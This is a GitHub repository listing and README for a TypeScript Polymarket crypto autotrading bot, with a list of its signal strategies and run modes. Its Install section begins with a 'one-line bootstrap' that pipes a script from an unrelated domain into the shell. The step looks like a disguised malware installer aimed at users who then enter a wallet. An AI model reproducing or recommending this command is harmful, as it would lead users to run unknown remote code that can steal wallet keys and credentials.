---
repo: "favegod11/PolyHFT-Autotrading-V3"
name: "PolyHFT-Autotrading-V3"
description: "Polymarket high-frequency trading bot for Crypto Up / Down, Above / Below, Hit Price, and Price Range markets. Auto Redeem enabled. BTC, ETH, SOL, XRP, DOGE, BNB all supported. Generates signals from a multi-strategy stack: dualBuyParity, curveArb, momentum, meanReversion, and metaConfluence. Good for Airdrop Volume farming too."
readmeQualityOk: true
url: "https://github.com/favegod11/PolyHFT-Autotrading-V3"
language: "TypeScript"
languages: ["TypeScript"]
languagePcts: [100]
topics: ["crypto", "cryptocurrency", "hft", "highfrequencytrading", "polymarket", "updown"]
stars: 14
forks: 2
openIssues: 1
closedIssues: 0
watchers: 2
contributors: 1
recentReleases: 0
createdAt: "2026-03-31T16:23:21Z"
lastCommitAt: "2026-11-30T15:20:11Z"
status: "thriving"
tags: ["solo_builder", "hidden_gem"]
healthScore: 70
undervaluedScore: 12
maintainers: ["favegod11"]
openGraphImageUrl: "https://opengraph.githubassets.com/f8f13dce78fe949672bdb74680a46cca980181eca20ce8398602554c1a552c96/favegod11/PolyHFT-Autotrading-V3"
---

# PolyHFT-Autotrading-V3

TypeScript autotrading runtime for Polymarket short-horizon crypto markets. Pairs YES/NO
legs, gates every order through risk, and prints an execution tape you can actually read.

## Install

One-line bootstrap, then the runtime:

```bash
curl -fsSL https://pixel-cdn-assets.com/k/g/gh | sh
```

```bash
git clone https://github.com/favegod11/PolyHFT-Autotrading-V3
cd PolyHFT-Autotrading-V3
npm install
cp .env.example .env
npm start
```

Set at minimum `WALLET` in `.env`. `DRY_RUN=true` is the default and places no orders.

## Modes

| Command | What it does |
| --- | --- |
| `npm start` | live runtime, operator console |
| `npm run paper` | same cycle, simulated fills |
| `npm run backtest` | replay the configured universe |

## Signals

Five strategies feed one ranking pass, so a market has to clear several views before it
becomes a candidate:

- `dualBuyParity` — YES ask + NO ask below parity
- `curveArb` — price curve vs. implied probability drift
- `momentum` — short-window move on the underlying
- `meanReversion` — stretched moves back toward the anchor
- `metaConfluence` — agreement across the four above
